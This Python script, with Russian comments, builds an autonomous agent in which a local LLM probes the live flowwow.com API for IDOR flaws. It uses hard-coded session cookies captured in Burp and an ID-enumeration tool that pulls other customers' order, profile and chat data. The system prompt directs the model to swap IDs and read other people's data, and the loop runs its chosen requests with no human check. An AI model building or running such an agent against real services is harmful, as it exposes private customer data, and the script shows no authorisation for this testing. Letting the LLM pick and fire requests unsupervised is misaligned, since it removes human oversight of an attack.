import requests
import json
import re

OLLAMA_URL = "http://localhost:11434/api/generate"
MODEL = "qwen2.5-coder:7b"

# === АВТОРИЗАЦИЯ (из Burp) ===
COOKIES = {
    "spid": "1782479018643_f87b1a9d5499913a0af7c0388e2e4364_7kuuoxibs9fx7fn0",
    "spsc": "1782479694153_64eced0d3b338deb5c9b4dfa8472eb59_mL6gwoNrBVAovHZBBhMssHW2FHqY7N3cHQ9s9-Gz5s-BgH79A7h1UzHI6NNzOEcyZ",
    "guest_id": "1051584513959999700",
    "city_id": "25"
}

BASE_HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:152.0) Gecko/20100101 Firefox/152.0",
    "Accept": "application/json",
    "Accept-Language": "ru,en-US;q=0.9,en;q=0.8",
    "Device-Unique-Id": "536593bc-9a3a-4f39-964e-b78991efb446-d26-h20-m03-s49-ms515-Firefox-dsktp",
    "Canonical-Url": "https://clientweb.flowwow.com",
    "Origin": "https://flowwow.com",
    "Referer": "https://flowwow.com/"
}

# === ИНСТРУМЕНТЫ ===

def http_get(url, headers=None):
    """GET-запрос с авторизацией"""
    try:
        h = BASE_HEADERS.copy()
        if headers:
            h.update(headers)
        r = requests.get(url, headers=h, cookies=COOKIES, timeout=10)
        body = r.text[:2000]
        return f"Status: {r.status_code}\nBody: {body}"
    except Exception as e:
        return f"Error: {e}"

def http_post(url, data, headers=None):
    """POST-запрос с авторизацией"""
    try:
        h = BASE_HEADERS.copy()
        h["Content-Type"] = "application/json"
        if headers:
            h.update(headers)
        r = requests.post(url, headers=h, json=data, cookies=COOKIES, timeout=10)
        body = r.text[:2000]
        return f"Status: {r.status_code}\nBody: {body}"
    except Exception as e:
        return f"Error: {e}"

def enumerate_ids(url_template, start, end, headers=None):
    """Перебор ID с авторизацией"""
    results = []
    start = int(start)
    end = int(end)
    for i in range(start, end + 1):
        url = url_template.replace("{id}", str(i))
        try:
            h = BASE_HEADERS.copy()
            if headers:
                h.update(headers)
            r = requests.get(url, headers=h, cookies=COOKIES, timeout=5)
            if r.status_code == 200 and len(r.text) > 10:
                results.append({
                    "id": i,
                    "status": r.status_code,
                    "size": len(r.text),
                    "body": r.text[:300]
                })
        except:
            pass
    return json.dumps(results, ensure_ascii=False)

TOOLS = {
    "http_get": http_get,
    "http_post": http_post,
    "enumerate_ids": enumerate_ids
}

SYSTEM = """Ты — агент для тестирования безопасности Flowwow.

Известные эндпоинты:
- /apiuser/catalog/getOrdersData/ — данные заказов
- /apiuser/catalog/getProducts/ — товары
- /apiuser/user/profile — профиль
- /apiuser/chat/list — чаты
- /apiuser/order/{id} — детали заказа

Ищи IDOR: меняй ID в URL и параметрах, проверяй чужие данные.

Инструменты:
1. http_get(url, headers) — GET
2. http_post(url, data, headers) — POST
3. enumerate_ids(url_template, start, end, headers) — перебор ID

Формат:
THOUGHT: [мысль]
ACTION: [инструмент]
ARGS: {JSON}

Пример:
THOUGHT: Проверю заказы с ID 1-10
ACTION: enumerate_ids
ARGS: {"url_template": "https://clientweb.flowwow.com/apiuser/order/{id}", "start": 1, "end": 10}
"""

def call_llm(prompt, context=""):
    full_prompt = SYSTEM + "\n\nКонтекст:\n" + context + "\n\nЗадача: " + prompt
    try:
        r = requests.post(OLLAMA_URL, json={
            "model": MODEL,
            "prompt": full_prompt,
            "stream": False
        }, timeout=120)
        return r.json().get("response", "")
    except Exception as e:
        return f"Error: {e}"

def parse_action(response):
    lines = response.strip().split('\n')
    action = None
    args_str = ""
    found = None
    
    for i, line in enumerate(lines):
        if line.startswith("ACTION:"):
            action = line.replace("ACTION:", "").strip()
        elif line.startswith("ARGS:"):
            args_str = line.replace("ARGS:", "").strip()
            if not args_str.endswith("}"):
                for j in range(i+1, min(i+5, len(lines))):
                    args_str += " " + lines[j].strip()
                    if lines[j].strip().endswith("}"):
                        break
        elif line.startswith("FOUND:"):
            found = line.replace("FOUND:", "").strip()
    
    if found:
        return "FOUND", {"description": found}
    
    if action and args_str:
        try:
            if not args_str.startswith("{"):
                match = re.search(r'\{.*\}', args_str, re.DOTALL)
                if match:
                    args_str = match.group(0)
            args = json.loads(args_str)
            return action, args
        except:
            return action, {}
    
    return None, None

def run_agent(target, max_steps=15):
    context = f"Цель: {target}\n"
    
    print(f"[*] Запуск агента. Цель: {target}")
    print(f"[*] Авторизация: cookies загружены")
    print(f"[*] Максимум шагов: {max_steps}\n")
    
    for step in range(1, max_steps + 1):
        print(f"\n{'='*50}")
        print(f"Шаг {step}")
        print('='*50)
        
        response = call_llm(f"Продолжи тестирование. Что делать дальше?", context)
        print(f"LLM:\n{response}\n")
        
        action, args = parse_action(response)
        print(f"Парсинг: action={action}, args={args}")
        
        if action == "FOUND":
            print(f"\n🔴 НАЙДЕНА УЯЗВИМОСТЬ: {args['description']}")
            break
        
        if action and action in TOOLS:
            print(f"[*] Выполняю: {action}({args})")
            try:
                result = TOOLS[action](**args)
                print(f"[*] Результат:\n{result[:500]}\n")
                context += f"\nStep {step}: {action}({args})\nResult: {result[:500]}\n"
            except Exception as e:
                print(f"[!] Ошибка: {e}")
                context += f"\nStep {step}: {action} — Error: {e}\n"
        else:
            print(f"[!] Не распознано: action={action}")
            context += f"\nStep {step}: No valid action\n"
    
    print("\n" + "="*50)
    print("ИТОГ")
    print("="*50)
    print(context)

if __name__ == "__main__":
    target = "clientweb.flowwow.com"
    run_agent(target, max_steps=15)
